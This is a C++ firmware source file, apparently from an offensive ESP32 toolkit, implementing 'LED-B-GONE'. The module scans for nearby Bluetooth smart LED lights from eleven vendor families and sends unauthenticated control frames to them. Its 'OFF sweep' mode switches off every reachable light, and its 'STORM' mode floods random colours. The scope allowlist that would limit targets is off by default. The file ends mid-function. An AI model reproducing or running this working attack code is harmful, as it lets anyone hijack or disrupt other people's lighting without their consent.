#pragma once
// ===========================================================================
//  LED-B-GONE backend select. Guard order matters: the Tab5 build ALSO defines
//  EVIL_BLE_DISABLED (its host NimBLE is off), so the Tab5 branch must be tested
//  FIRST or it would fall through to the stub. On the Tab5 the whole BLE stack
//  runs on the ESP32-C6 and is driven over ESP-Hosted custom RPC via C6BLE::*
//  (see core/c6_ble.h); only the BLE data layer is swapped, every UI/draw/scope/
//  heap-guard path below is the V1-faithful Cardputer code, unchanged.
//    defined(BOARD_TAB5)        -> BLE via the C6 GATT client (this branch)
//    !defined(EVIL_BLE_DISABLED)-> native NimBLE (Cardputer & co, UNCHANGED)
//    else                       -> inert stub (Core2 classic-ESP32, UNCHANGED)
// ===========================================================================
#if defined(BOARD_TAB5)
// --- Tab5 (ESP32-P4 + ESP32-C6) : LED-B-GONE over the C6 GATT client ---------
// Faithful port of the NimBLE module: same 11 family encoders, same scope/RSSI/
// family gates, same pixel-exact screens and state machine. The BLE data layer
// is the only thing swapped: BLEScan -> C6BLE scan, BLEClient -> C6BLE::Client,
// BLEAdvertisedDevice -> C6BLE::AdvDevice, findChar(uuid) -> discover-all +
// handle lookup, writeValue -> Client::write(valHandle, ..., withResp=false).
#include <Arduino.h>
#include "ble_adv_svc.h"   // raw-ADV service-UUID match (NimBLE-free: only <Arduino.h>)
#include <cstdio>
#include <cstring>
#include <vector>
#include <string>
#include "../../core/c6_ble.h"   // C6BLE::{AdvDevice,ScanCallbacks,Client,GattSvc,GattChr}
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/str_compat.h"
#include "../../core/theme.h"
#include "../../core/layout.h"

namespace evil {
namespace ledbg {

// ---- palette (RGB565), mapped from the V1 LB_* / menu*Color set ----
static constexpr Color LB_BG    = color::Black;
static constexpr Color LB_HEAD  = 0x480F;   // violet title bar
static constexpr Color LB_WHITE = color::White;
static constexpr Color LB_GREY  = 0x8C71;
static constexpr Color LB_OK    = color::Green;
static constexpr Color LB_BAD   = 0xF922;
static constexpr Color LB_ACC   = color::Cyan;
static constexpr Color SEL_BG   = color::Navy;    // menuSelectedBackgroundColor
static constexpr Color TXT_UNF  = color::White;   // menuTextUnFocusedColor
static constexpr Color TXT_FOC  = color::Green;   // menuTextFocusedColor

static inline Color rgb565(uint8_t r, uint8_t g, uint8_t b) {
  return (Color)(((r & 0xF8) << 8) | ((g & 0xFC) << 3) | (b >> 3));
}

enum Fam { FAM_NONE = 0, FAM_ELK, FAM_TRIONES, FAM_ZENGGE, FAM_SP110E, FAM_GOVEE,
           FAM_IDEAL, FAM_HILITE, FAM_BJLED, FAM_A0CRC, FAM_PLAYBULB, FAM_YEELIGHT, FAM_COUNT };
static const char* FAM_LBL[FAM_COUNT] = { "-","ELK","Triones","Zengge","SP110E","Govee",
           "iDeal","HiLite","BJ_LED","A0crc","Playbulb","Yeelight" };
static const uint16_t FAM_COL[FAM_COUNT] = { 0x8410,0x07FF,0xFD20,0x07E0,0xFFE0,0x061F,
           0xF81F,0xFBE0,0xAFE5,0x867F,0xFDA0,0xF800 };

// Target now carries the raw address (MSB-first) + addr type instead of a stored
// BLEAdvertisedDevice: the C6 GATT client connects by (mac6_msb, addrType).
struct Target {
  uint8_t mac[6];       // MSB-first, as C6BLE::Addr::getNative()
  uint8_t addrType;
  Fam    fam;
  String name;
  String addr;
  int    rssi;
};

// scan results (written by the C6BLE scan worker task while SCANNING only, read by
// loop() only after the scan is stopped; g_scanning + a settle delay in stopScan()
// guarantee the worker is quiesced before loop() touches the vector).
static std::vector<Target> g_targets;
// all characteristics of the currently-connected peer (C6 discovers services then
// characteristics explicitly; this is the flattened cache findValHandle() reads).
static std::vector<C6BLE::GattChr> g_allChars;
static volatile bool g_scanning = false;
// per-scan runtime gates
static int  g_rssiMin = -70;
static bool g_scopeOn = false;
static bool g_famEnabled[FAM_COUNT] = { false,true,true,true,true,true,true,true,true,true,true,true };
static std::vector<String> g_scope;   // cached allowlist (upper-case), loaded per scan

static inline void lg(const String& s) { Serial.println("[LEDBG] " + s); }

// ---- family detection: name prefix first, advertised service UUID as fallback
static bool pfx(const std::string& n, const char* p) {
  size_t l = strlen(p); return n.size() >= l && memcmp(n.c_str(), p, l) == 0;
}
static Fam detect(C6BLE::AdvDevice& d) {
  std::string n = d.getName();
  auto has = [&](uint16_t u) { return evil::bleadv::hasService16(d.getPayload(), d.getPayloadLength(), u); };  // raw-ADV parse
  if (pfx(n, "ISP-") || pfx(n, "IDEAL") || pfx(n, "ideal"))              return FAM_IDEAL;
  if (pfx(n, "Yeelight Blue"))                                          return FAM_YEELIGHT;
  if (pfx(n, "BJ_LED"))                                                 return FAM_BJLED;
  if (pfx(n, "PLAYBULB") || pfx(n, "MIPOW"))                            return FAM_PLAYBULB;
  if (pfx(n, "L7161") || pfx(n, "HiLight"))                             return FAM_HILITE;
  if (pfx(n, "ELK-BLE") || pfx(n, "MELK-") || pfx(n, "LEDBLE") || pfx(n, "XROCKER")
      || pfx(n, "ELK-BLEDDM") || pfx(n, "LotusLant") || pfx(n, "Lotus")
      || pfx(n, "LED-DEMO"))                                            return FAM_ELK;
  if (pfx(n, "Triones") || pfx(n, "Dream") || pfx(n, "BRGlight") || pfx(n, "QHM-")) return FAM_TRIONES;
  if (pfx(n, "LEDnetWF") || pfx(n, "IOTBT") || pfx(n, "SURPLIFE"))      return FAM_ZENGGE;
  if (pfx(n, "SP110E") || pfx(n, "SP107E") || pfx(n, "SP105E"))         return FAM_SP110E;
  if (pfx(n, "ihoment_H6") || pfx(n, "Govee_H6") || pfx(n, "GBK_H6"))   return FAM_GOVEE;
  if (has(0xFF02))  return FAM_PLAYBULB;
  if (has(0xE031))  return FAM_A0CRC;
  if (has(0xFFD5))  return FAM_TRIONES;
  if (has(0xFFE0))  return FAM_SP110E;
  if (has(0xFFF0))  return FAM_ELK;
  return FAM_NONE;
}

// write-target UUID per family, lowercase in the exact form C6BLE::gdetail::uuidToStr
// emits (16-bit = "%04x", 128-bit = full dashed) so GattChr.uuid compares equal.
static std::string writeUuidFor(const Target& t) {
  switch (t.fam) {
    case FAM_ELK:
      if (t.name.startsWith("LEDBLE") || t.name.startsWith("XROCKER")) return "ffe1";
      return "fff3";
    case FAM_TRIONES: return "ffd9";
    case FAM_ZENGGE:  return "ff01";
    case FAM_SP110E:  return "ffe1";
    case FAM_GOVEE:   return "00010203-0405-0607-0809-0a0b0c0d2b11";
    case FAM_IDEAL:   return "d44bc439-abfd-45a2-b575-925416129600";
    case FAM_HILITE:  return "6e400002-b5a3-f393-e0a9-e50e24dcca9e";
    case FAM_BJLED:   return "0000ee01-0000-1000-8000-00805f9b34fb";
    case FAM_PLAYBULB:return "fffc";
    case FAM_A0CRC:   return "a031";
    case FAM_YEELIGHT:return "fff1";
    default:          return "0000";
  }
}

// Fold a Bluetooth-SIG base UUID (0000xxxx-0000-1000-8000-00805f9b34fb) down to its
// 16-bit "xxxx" form, mirroring NimBLE BLEUUID::equals() base-UUID equivalence, so a
// characteristic the C6 reports as short OR as full-128 still matches the target.
static std::string canonUuid(const std::string& u) {
  if (u.size() == 36 && u.compare(0, 4, "0000") == 0 &&
      u.compare(8, 28, "-0000-1000-8000-00805f9b34fb") == 0)
    return u.substr(4, 4);
  return u;
}
static uint16_t findValHandle(const std::string& uuid) {
  std::string w = canonUuid(uuid);
  for (auto& c : g_allChars) if (canonUuid(c.uuid) == w) return c.valHandle;
  return 0xFFFF;
}

// ---- byte-exact frame encoders (V1 docs/LED-B-GONE.txt) ----
static uint8_t goveeXor(const uint8_t* p) { uint8_t x = 0; for (int i = 0; i < 19; i++) x ^= p[i]; return x; }
static uint16_t crc16modbus(const uint8_t* p, int n) {
  uint16_t c = 0xFFFF;
  for (int i = 0; i < n; i++) { c ^= p[i]; for (int b = 0; b < 8; b++) c = (c & 1) ? (c >> 1) ^ 0xA001 : (c >> 1); }
  return c;
}
static const uint8_t IDEAL_OFF[16] = {0x79,0xD1,0xDB,0xA4,0x09,0x19,0xC2,0x46,0xA8,0x58,0x0A,0xE7,0xD1,0x1B,0x78,0x84};
static const uint8_t IDEAL_ON [16] = {0x84,0xDD,0x50,0x42,0x37,0x41,0x50,0x89,0x7A,0xC8,0x2F,0x39,0x11,0x09,0x68,0xA8};

static int encColor(Fam f, uint8_t* b, uint8_t r, uint8_t g, uint8_t bl) {
  switch (f) {
    case FAM_ELK:     { uint8_t t[] = {0x7E,0x00,0x05,0x03,r,g,bl,0x00,0xEF}; memcpy(b,t,9); return 9; }
    case FAM_TRIONES: { uint8_t t[] = {0x56,r,g,bl,0x00,0xF0,0xAA};          memcpy(b,t,7); return 7; }
    case FAM_SP110E:  { uint8_t t[] = {r,g,bl,0x1E};                          memcpy(b,t,4); return 4; }
    case FAM_GOVEE:   { memset(b,0,20); b[0]=0x33; b[1]=0x05; b[2]=0x02; b[3]=r; b[4]=g; b[5]=bl;
                        b[19]=goveeXor(b); return 20; }
    case FAM_ZENGGE:  { uint8_t t[] = {0x00,0x05,0x80,0x00,0x00,0x05,0xE2,0x0B,r,g,bl}; memcpy(b,t,11); return 11; }
    case FAM_HILITE:  { uint8_t t[] = {0x55,0x07,0x01,r,g,bl};        memcpy(b,t,6); return 6; }
    case FAM_BJLED:   { uint8_t t[] = {0x69,0x96,0x05,0x02,r,g,bl};   memcpy(b,t,7); return 7; }
    case FAM_PLAYBULB:{ uint8_t t[] = {0x00,r,g,bl};                  memcpy(b,t,4); return 4; }
    case FAM_A0CRC:   { uint8_t t[] = {0xA0,0x15,0x06,r,g,bl,0,0};
                        uint16_t c = crc16modbus(t,6); t[6]=c&0xFF; t[7]=(c>>8)&0xFF; memcpy(b,t,8); return 8; }
    case FAM_IDEAL:   { memcpy(b, IDEAL_ON, 16); return 16; }
    case FAM_YEELIGHT:{ char s[20]; int k = snprintf(s,sizeof s,"%u,%u,%u,100",r,g,bl);
                        while (k < 18) s[k++] = ','; memcpy(b,s,18); return 18; }
    default: return 0;
  }
}
static int encBright(Fam f, uint8_t* b, uint8_t v) {
  switch (f) {
    case FAM_ELK:     { uint8_t t[] = {0x7E,0x00,0x01,v,0x00,0x00,0x00,0x00,0xEF}; memcpy(b,t,9); return 9; }
    case FAM_SP110E:  { uint8_t t[] = {v,0xED,0x29,0x2A};                          memcpy(b,t,4); return 4; }
    case FAM_GOVEE:   { memset(b,0,20); b[0]=0x33; b[1]=0x04; b[2]=v; b[19]=goveeXor(b); return 20; }
    case FAM_HILITE:  { uint8_t t[] = {0x55,0x03,0x01,v,0x02};                      memcpy(b,t,5); return 5; }
    default: return encColor(f, b, v, v, v);
  }
}
static int encStorm(Fam f, uint8_t* b) {
  uint8_t r = esp_random(), g = esp_random(), bl = esp_random();
  if (f == FAM_IDEAL) { memcpy(b, (esp_random() & 1) ? IDEAL_ON : IDEAL_OFF, 16); return 16; }
  if (f == FAM_TRIONES && (esp_random() & 1)) {
    uint8_t mm = 0x25 + (esp_random() % 0x14), ss = 0x01;
    uint8_t t[] = {0xBB, mm, ss, 0x44}; memcpy(b, t, 4); return 4;
  }
  return encColor(f, b, r, g, bl);
}

// ---- scope allowlist + attackable gate ----
static bool inScope(const String& addr) {
  if (!g_scopeOn) return true;
  if (g_scope.empty()) return false;
  String want = addr; want.toUpperCase();
  for (auto& l : g_scope) if (l.length() && want.indexOf(l) >= 0) return true;
  return false;
}
static bool attackable(const Target& t) {
  return g_famEnabled[t.fam] && t.rssi >= g_rssiMin && inScope(t.addr);
}
static void loadScope() {
  g_scope.clear();
  storage().forEachLine("/evil/ble/ledbgone_scope.txt", [&](const String& ln) {
    String l = ln; l.trim(); l.toUpperCase();
    if (l.length()) g_scope.push_back(l);
    return true;
  });
}

// ---- GATT discovery: flatten every service's characteristics into g_allChars ----
static void discoverAll(C6BLE::Client& cli) {
  g_allChars.clear();
  if (!cli.discoverServices(6000)) return;
  for (auto& s : cli.services) {        // discoverChars() touches cli.chars only, not .services
    if (!cli.connected()) break;
    if (cli.discoverChars(s.start, s.end, 6000))
      for (auto& c : cli.chars) g_allChars.push_back(c);
  }
}

// ---- blocking connect (reuses one client), family OFF sequence ----
static bool doConnect(C6BLE::Client& cli, Target& t) {
  for (int a = 0; a < 4; a++) {
    if (cli.connected()) cli.disconnect();
    if (cli.connect(t.mac, t.addrType, 8000)) { discoverAll(cli); return true; }
    delay(300);
  }
  return false;
}
static bool familyOff(C6BLE::Client& cli, Target& t) {
  delay(150);   // pacing parity with V1 (discovery already done in doConnect)
  if (t.fam == FAM_SP110E) {
    uint16_t e2 = findValHandle("ffe2");
    uint16_t e1 = findValHandle("ffe1");
    if (e2 != 0xFFFF) { uint8_t i0[] = {0x01,0x00};            cli.write(e2, i0, 2, false); delay(60); }
    if (e1 == 0xFFFF) return false;
    uint8_t i1[] = {0x01,0xB7,0xE3,0xD5};                      cli.write(e1, i1, 4, false); delay(60);
    uint8_t o1[] = {0xB0,0x4F,0xC2,0xAB};                      cli.write(e1, o1, 4, false); delay(80);
    uint8_t o2[] = {0x00,0x00,0x00,0xAB};                      cli.write(e1, o2, 4, false);
    return true;
  }
  uint16_t ch = findValHandle(writeUuidFor(t));
  if (ch == 0xFFFF) return false;
  switch (t.fam) {
    case FAM_ELK: {
      uint8_t v0[] = {0x7E,0x00,0x04,0x00,0x00,0x00,0xFF,0x00,0xEF}; cli.write(ch,v0,9,false); delay(90);
      uint8_t v1[] = {0x7E,0x07,0x04,0x00,0x00,0x00,0x02,0x01,0xEF}; cli.write(ch,v1,9,false); delay(90);
      uint8_t v2[] = {0x7E,0x04,0x04,0x00,0x00,0x00,0xFF,0x00,0xEF}; cli.write(ch,v2,9,false); delay(90);
      if (t.name.startsWith("XROCKER")) { uint8_t xr[] = {0x7B,0xFF,0x04,0x00,0xFF,0xFF,0xFF,0xFF,0xBF}; cli.write(ch,xr,9,false); }
      return true; }
    case FAM_TRIONES: { uint8_t off[] = {0xCC,0x24,0x33}; cli.write(ch,off,3,false); return true; }
    case FAM_ZENGGE: {
      uint8_t env[] = {0x00,0x04,0x80,0x00,0x00,0x04,0x71,0x24,0x0F,0xA4}; cli.write(ch,env,10,false); delay(90);
      uint8_t raw[] = {0x71,0x24,0x0F,0xA4};                              cli.write(ch,raw,4,false);  return true; }
    case FAM_GOVEE: {
      uint8_t p[20]; memset(p,0,20); p[0]=0x33; p[1]=0x01; p[2]=0x00; p[19]=goveeXor(p);
      cli.write(ch,p,20,false); delay(90);
      uint8_t b[20]; memset(b,0,20); b[0]=0x33; b[1]=0x04; b[2]=0x14; b[19]=goveeXor(b);
      cli.write(ch,b,20,false); return true; }
    case FAM_IDEAL:   { cli.write(ch, IDEAL_OFF, 16, false); return true; }
    case FAM_HILITE:  { uint8_t off[] = {0x55,0x01,0x02,0x00}; cli.write(ch,off,4,false); return true; }
    case FAM_BJLED:   { uint8_t off[] = {0x69,0x96,0x02,0x01,0x00}; cli.write(ch,off,5,false); return true; }
    case FAM_A0CRC:   { uint8_t off[] = {0xA0,0x11,0x04,0x00,0x70,0xE1}; cli.write(ch,off,6,false); return true; }
    case FAM_PLAYBULB:{ uint8_t off[] = {0x00,0x00,0x00,0x00}; cli.write(ch,off,4,false); return true; }
    case FAM_YEELIGHT:{ uint8_t off[18]; memset(off, ',', 18); off[3] = '0'; cli.write(ch,off,18,false); return true; }
    default: return false;
  }
}

// ---- C6BLE scan callback: collect LED targets (dedup by addr) ----
class ScanCB : public C6BLE::ScanCallbacks {
  void onResult(C6BLE::AdvDevice& d) override {
    if (!g_scanning) return;   // worker task may fire once more after scanStop(); ignore it
    Fam f = detect(d);
    if (f == FAM_NONE) return;
    String addr = String(d.getAddress().toString().c_str());
    for (auto& e : g_targets) if (e.addr == addr) return;
    if (g_targets.size() >= 40) return;
    Target t;
    memcpy(t.mac, d.getAddress().getNative(), 6);
    t.addrType = d.getAddressType();
    t.fam = f;
    String nm = String(d.getName().c_str());
    t.name = nm.length() ? nm : (String("(") + FAM_LBL[f] + ")");
    t.addr = addr; t.rssi = d.getRSSI();
    g_targets.push_back(t);
    lg(String("found ") + t.name + " [" + FAM_LBL[f] + "] " + t.addr + " " + t.rssi + "dBm"
       + (attackable(t) ? "" : " (hors-scope/faible)"));
  }
};

// ---- UI helpers (facade), pixel-identical to V1 lb* helpers ----
static uint8_t lb_spin = 0;
static inline char lbSpin() { static const char s[] = "|/-\\"; return s[lb_spin & 3]; }
static void lbHeader(Display& d, const char* title, const char* right = nullptr) {
  int W = d.width();
  d.fillRect(0, 0, W, lay::px(d, 16), LB_HEAD);
  d.setText(LB_WHITE, LB_HEAD, lay::body(d));
  d.text(lay::px(d, 5), lay::px(d, 4), title);
  if (right) { int tw = d.textWidth(right); d.text(W - tw - lay::px(d, 5), lay::px(d, 4), right); }
}
static void lbFooter(Display& d, const char* t) {
  int W = d.width(), H = d.height();
  d.fillRect(0, H - lay::px(d, 12), W, lay::px(d, 12), LB_HEAD);
  d.setText(LB_WHITE, LB_HEAD, lay::body(d));
  d.text(lay::px(d, 4), H - lay::px(d, 10), t);
}
static void lbChip(Display& d, int x, int y, const char* txt, uint16_t col) {
  d.setText(col, LB_BG, lay::body(d)); int tw = d.textWidth(txt);
  d.drawRoundRect(x, y, tw + lay::px(d, 6), lay::px(d, 11), lay::px(d, 2), col);
  d.text(x + lay::px(d, 3), y + lay::px(d, 2), txt);
}
static void lbBars(Display& d, int x, int y, int rssi) {
  int bars = rssi >= -50 ? 4 : rssi >= -62 ? 3 : rssi >= -72 ? 2 : rssi >= -85 ? 1 : 0;
  for (int i = 0; i < 4; i++) { int bh = lay::px(d, 2 + i * 2); d.fillRect(x + i * lay::px(d, 4), y + lay::px(d, 9) - bh, lay::px(d, 3), bh, i < bars ? LB_OK : LB_GREY); }
}
static void lbBar(Display& d, int x, int y, int w, int h, float fr, uint16_t col) {
  if (fr < 0) fr = 0; if (fr > 1) fr = 1;
  d.drawRoundRect(x, y, w, h, lay::px(d, 2), LB_GREY); int fw = (int)((w - lay::px(d, 4)) * fr);
  if (fw > 0) d.fillRoundRect(x + lay::px(d, 2), y + lay::px(d, 2), fw, h - lay::px(d, 4), lay::px(d, 1), col);
}

}  // namespace ledbg

// ===========================================================================
//  Module  (Tab5 / C6 GATT client) - state machine identical to the NimBLE one
// ===========================================================================
class LedBGoneModule : public Module {
 public:
  const char* name() const override { return "LED-B-Gone"; }
  uint32_t    caps() const override { return CAP_BLE | CAP_SD; }
  uint16_t    heapBudgetK() const override { return 45; }

  bool enter(Context& ctx) override {
    using namespace ledbg;
    ctx.display.beginBuffer(8);   // flicker-free scope; off-screen canvas before BLE
    radio().acquire(Radio::BLE);
    C6BLE::begin();               // bring up the C6 RPC channel / scan worker
    startScan();
    return true;
  }

  Tick loop(Context& ctx) override {
    using namespace ledbg;
    switch (st_) {
      case SCANNING: return runScan(ctx);
      case LIST:     return runList(ctx);
      case SWEEP:    return runSweep(ctx);
      case STORM:    return runStorm(ctx);
      case PANEL:    return runPanel(ctx);
      case SETTINGS: return runSettings(ctx);
      case BANNER:   return runBanner(ctx);
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    using namespace ledbg;
    (void)ctx;
    stopScan();
    if (client_.connected()) client_.disconnect();
    radio().release();
    ledbg::g_targets.clear();
    ledbg::g_allChars.clear();
    ctx.display.endBuffer();
  }

 private:
  enum St { SCANNING, LIST, SWEEP, STORM, PANEL, SETTINGS, BANNER };
  St  st_ = SCANNING;
  int sel_ = 0, lastSel_ = -1, lastCount_ = -1;
  uint32_t scanUntil_ = 0, bannerUntil_ = 0;
  St  bannerNext_ = LIST;
  String b1_, b2_; Color bcol_ = ledbg::LB_ACC;
  // sweep/storm/panel/settings cursors
  int sweepIdx_ = 0, sweepOk_ = 0, sweepKo_ = 0, sweepSkip_ = 0;
  std::vector<int> stormIdx_; size_t stormCur_ = 0; uint32_t stormFrames_ = 0;
  int setSel_ = 0, setLast_ = -1;
  bool panelConnected_ = false; uint8_t pHue_ = 0, pBri_ = 0x80; bool pOn_ = true; String pLast_ = "pret";
  ledbg::ScanCB cb_;
  C6BLE::Client client_;

  void startScan() {
    using namespace ledbg;
    g_targets.clear();
    loadScope();
    g_scanning = true;
    C6BLE::setScanCallbacks(&cb_);
    C6BLE::scanStart(true, 45, 30);    // active; stopped after 5s (V1 itvl/win)
    scanUntil_ = millis() + 5000;
    st_ = SCANNING;
    lg("scan start");
  }
  void stopScan() {
    using namespace ledbg;
    g_scanning = false;
    C6BLE::scanStop();
    C6BLE::setScanCallbacks(nullptr);
    delay(20);   // let any in-flight worker callback finish before loop() reads g_targets
  }
  void toBanner(Context& ctx, const char* l1, const char* l2, Color col, St next, uint32_t ms = 1200) {
    (void)ctx; b1_ = l1; b2_ = l2 ? l2 : ""; bcol_ = col; bannerNext_ = next;
    bannerUntil_ = millis() + ms; st_ = BANNER;
  }
  void drawBanner(Display& d, const char* l1, const char* l2, Color col) {
    using namespace ledbg;
    d.clear(LB_BG); lbHeader(d, "LED-B-GONE");
    d.setText(col, LB_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 44), l1);
    if (l2 && l2[0]) { d.setText(LB_GREY, LB_BG, lay::body(d)); d.text(lay::px(d, 8), lay::px(d, 72), l2); }
    d.flush();
  }

  // --------- SCANNING ---------
  Tick runScan(Context& ctx) {
    using namespace ledbg;
    Display& d = ctx.display;
    d.clear(LB_BG); lbHeader(d, "LED-B-GONE");
    d.setText(TXT_FOC, LB_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 44), "Scan BLE...");
    d.setText(LB_GREY, LB_BG, lay::body(d)); d.text(lay::px(d, 8), lay::px(d, 72), "familles LED (5s)");
    d.flush();
    if (millis() >= scanUntil_) {
      stopScan();
      lg(String("scan done, ") + (int)g_targets.size() + " LED target(s)");
      sel_ = 0; lastSel_ = -1; lastCount_ = -1; st_ = LIST;
    }
    return Tick::CONTINUE;
  }

  // --------- LIST ---------
  Tick runList(Context& ctx) {
    using namespace ledbg;
    int N = (int)g_targets.size();
    if (sel_ >= N) sel_ = N ? N - 1 : 0;
    if (sel_ != lastSel_ || N != lastCount_) { drawTargets(ctx.display); lastSel_ = sel_; lastCount_ = N; }
    switch (ctx.nav) {
      case Nav::BACK:   return Tick::DONE;
      case Nav::UP:     if (N) { sel_ = (sel_ - 1 + N) % N; } break;
      case Nav::DOWN:   if (N) { sel_ = (sel_ + 1) % N; } break;
      case Nav::SELECT: if (N) { startPanel(ctx); } break;
      default: break;
    }
    switch (ctx.key) {
      case 'o': if (N) { sweepIdx_ = 0; sweepOk_ = sweepKo_ = sweepSkip_ = 0; st_ = SWEEP; lg("OFF sweep start"); } break;
      case 's': if (N) startStorm(); break;
      case 'r': startScan(); break;
      case 'c':   // 'c' (in the stick PICKSET) opens Settings too: 'g' is outside it, so the
      case 'g': setSel_ = 0; setLast_ = -1; st_ = SETTINGS; break;  // Settings page was unreachable on every button board
      default: break;
    }
    return Tick::CONTINUE;
  }
  void drawTargets(Display& d) {
    using namespace ledbg;
    d.clear(theme().menuBg); int W = d.width();
    int N = (int)g_targets.size();
    char hr[20]; snprintf(hr, sizeof hr, "%d%s", N, g_scopeOn ? " SCOPE" : "");
    lbHeader(d, "LED-B-GONE", hr);
    if (N == 0) {
      d.setText(LB_GREY, theme().menuBg, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 50), "no LED target");
      d.setText(LB_GREY, theme().menuBg, lay::body(d)); d.text(lay::px(d, 8), lay::px(d, 74), "press 'r' to rescan");
      lbFooter(d, "ENT panel  o OFF  s STORM  r scan  g cfg"); d.flush(); return;
    }
    const int top = lay::px(d, 20), lh = lay::px(d, 17), maxRows = (d.height() - top - lay::px(d, 14)) / lh;
    int first = 0;
    if (N > maxRows) { first = sel_ - maxRows / 2; if (first < 0) first = 0;
      if (first > N - maxRows) first = N - maxRows; }
    for (int i = 0; i < maxRows && first + i < N; i++) {
      int idx = first + i, y = top + i * lh;
      const Target& x = g_targets[idx];
      bool on = (idx == sel_), live = attackable(x);
      if (on) d.fillRoundRect(lay::px(d, 1), y - lay::px(d, 1), W - lay::px(d, 2), lh - lay::px(d, 1), lay::px(d, 3), theme().menuSelBg);
      char nm[16]; snprintf(nm, sizeof nm, "%-11.11s", x.name.c_str());
      d.setText(on ? LB_WHITE : (live ? theme().menuTextUnfoc : LB_GREY), on ? theme().menuSelBg : theme().menuBg, lay::title(d));
      d.text(lay::px(d, 5), y + lay::px(d, 2), nm);
      lbChip(d, lay::rx(d, 128), y + lay::px(d, 1), FAM_LBL[x.fam], FAM_COL[x.fam]);
      lbBars(d, W - lay::px(d, 20), y + lay::px(d, 3), x.rssi);
    }
    lbFooter(d, "ENT panel  o OFF  s STORM  r scan  g cfg"); d.flush();
  }

  // --------- OFF SWEEP (one target per frame) ---------
  Tick runSweep(Context& ctx) {
    using namespace ledbg;
    Display& d = ctx.display;
    int N = (int)g_targets.size();
    if (ctx.nav == Nav::BACK || ctx.key == '\b') { lg("OFF sweep aborted"); toBanner(ctx, "OFF sweep fini",
        (String("OK ") + sweepOk_ + "  KO " + sweepKo_ + "  skip " + sweepSkip_).c_str(), TXT_FOC, LIST); return Tick::CONTINUE; }
    if (sweepIdx_ >= N) {
      lg(String("OFF sweep done OK=") + sweepOk_ + " KO=" + sweepKo_ + " skip=" + sweepSkip_);
      toBanner(ctx, "OFF sweep fini",
        (String("OK ") + sweepOk_ + "  KO " + sweepKo_ + "  skip " + sweepSkip_).c_str(), TXT_FOC, LIST);
      return Tick::CONTINUE;
    }
    int W = d.width();
    d.clear(LB_BG);
    char hr[16]; snprintf(hr, sizeof hr, "%d/%d", sweepIdx_ + 1, N);
    lbHeader(d, "OFF SWEEP", hr);
    lbBar(d, lay::px(d, 8), lay::px(d, 24), W - lay::px(d, 16), lay::px(d, 12), (float)(sweepIdx_ + 1) / (float)N, LB_ACC);
    char nm[16]; snprintf(nm, sizeof nm, "%-12.12s", g_targets[sweepIdx_].name.c_str());
    d.setText(LB_WHITE, LB_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 46), nm);
    lbChip(d, lay::px(d, 8), lay::px(d, 66), FAM_LBL[g_targets[sweepIdx_].fam], FAM_COL[g_targets[sweepIdx_].fam]);
    char ok[12], ko[12], sk[14];
    snprintf(ok, sizeof ok, "OK %d", sweepOk_); snprintf(ko, sizeof ko, "KO %d", sweepKo_); snprintf(sk, sizeof sk, "skip %d", sweepSkip_);
    d.setText(LB_OK, LB_BG, lay::title(d));  d.text(lay::px(d, 8), lay::px(d, 86), ok);
    d.setText(LB_BAD, LB_BG, lay::title(d)); d.text(lay::px(d, 70), lay::px(d, 86), ko);
    d.setText(LB_GREY, LB_BG, lay::title(d)); d.text(lay::rx(d, 140), lay::px(d, 86), sk);
    lbFooter(d, "DEL = stop"); d.flush();
    // do the work for this target (blocking)
    Target& t = g_targets[sweepIdx_];
    if (!attackable(t)) { sweepSkip_++; lg(String("skip ") + t.name); }
    else if (!doConnect(client_, t)) { sweepKo_++; lg(String("KO connect ") + t.name); }
    else {
      bool wrote = familyOff(client_, t);
      client_.disconnect();
      if (wrote) { sweepOk_++; lg(String("OFF sent -> ") + t.name); }
      else       { sweepKo_++; lg(String("KO char   -> ") + t.name); }
      delay(200);   // V1 inter-target pacing (4 x 50ms), only after a connect
    }
    sweepIdx_++;
    return Tick::CONTINUE;
  }

  // --------- STORM (one target burst per frame, round-robin) ---------
  void startStorm() {
    using namespace ledbg;
    stormIdx_.clear(); stormFrames_ = 0; stormCur_ = 0;
    for (int i = 0; i < (int)g_targets.size(); i++) if (attackable(g_targets[i])) stormIdx_.push_back(i);
    lg("STORM start");
    st_ = STORM;
  }
  Tick runStorm(Context& ctx) {
    using namespace ledbg;
    Display& d = ctx.display;
    if (ctx.nav == Nav::BACK || ctx.key == '\b') { lg(String("STORM done frames=") + stormFrames_);
      toBanner(ctx, "STORM fini", (String(stormFrames_) + " trames").c_str(), TXT_FOC, LIST, 800); return Tick::CONTINUE; }
    if (stormIdx_.empty()) { toBanner(ctx, "STORM", "aucune cible dans le scope", color::Red, LIST, 1000); return Tick::CONTINUE; }
    Target& x = g_targets[stormIdx_[stormCur_ % stormIdx_.size()]];
    if (doConnect(client_, x)) {
      delay(150);
      uint16_t ch;
      if (x.fam == FAM_SP110E) {
        uint16_t e2 = findValHandle("ffe2");
        if (e2 != 0xFFFF) { uint8_t i0[] = {0x01,0x00}; client_.write(e2, i0, 2, false); delay(50); }
        ch = findValHandle("ffe1");
        if (ch != 0xFFFF) { uint8_t i1[] = {0x01,0xB7,0xE3,0xD5}; client_.write(ch, i1, 4, false); delay(50); }
      } else ch = findValHandle(writeUuidFor(x));
      if (ch != 0xFFFF) {
        for (int k = 0; k < 6; k++) {
          uint8_t buf[24]; int n = encStorm(x.fam, buf);
          if (n) { client_.write(ch, buf, n, false); stormFrames_++; }
          int W = d.width(); d.clear(LB_BG);
          char hr[8]; snprintf(hr, sizeof hr, "%c", lbSpin()); lb_spin++;
          lbHeader(d, "STORM", hr);
          char nm[12]; snprintf(nm, sizeof nm, "%-9.9s", x.name.c_str());
          d.setText(FAM_COL[x.fam], LB_BG, lay::big(d)); d.text(lay::px(d, 8), lay::px(d, 34), nm);
          lbChip(d, lay::px(d, 8), lay::px(d, 60), FAM_LBL[x.fam], FAM_COL[x.fam]);
          char fr[20]; snprintf(fr, sizeof fr, "frames: %u", (unsigned)stormFrames_);
          d.setText(LB_WHITE, LB_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 82), fr);
          lbFooter(d, "DEL = stop"); d.flush();
          (void)W; delay(80);
          // V1 STORM aborts every frame (src/ledbgone.h:438), not just per-target. DEL = stop now.
          board().input->update();
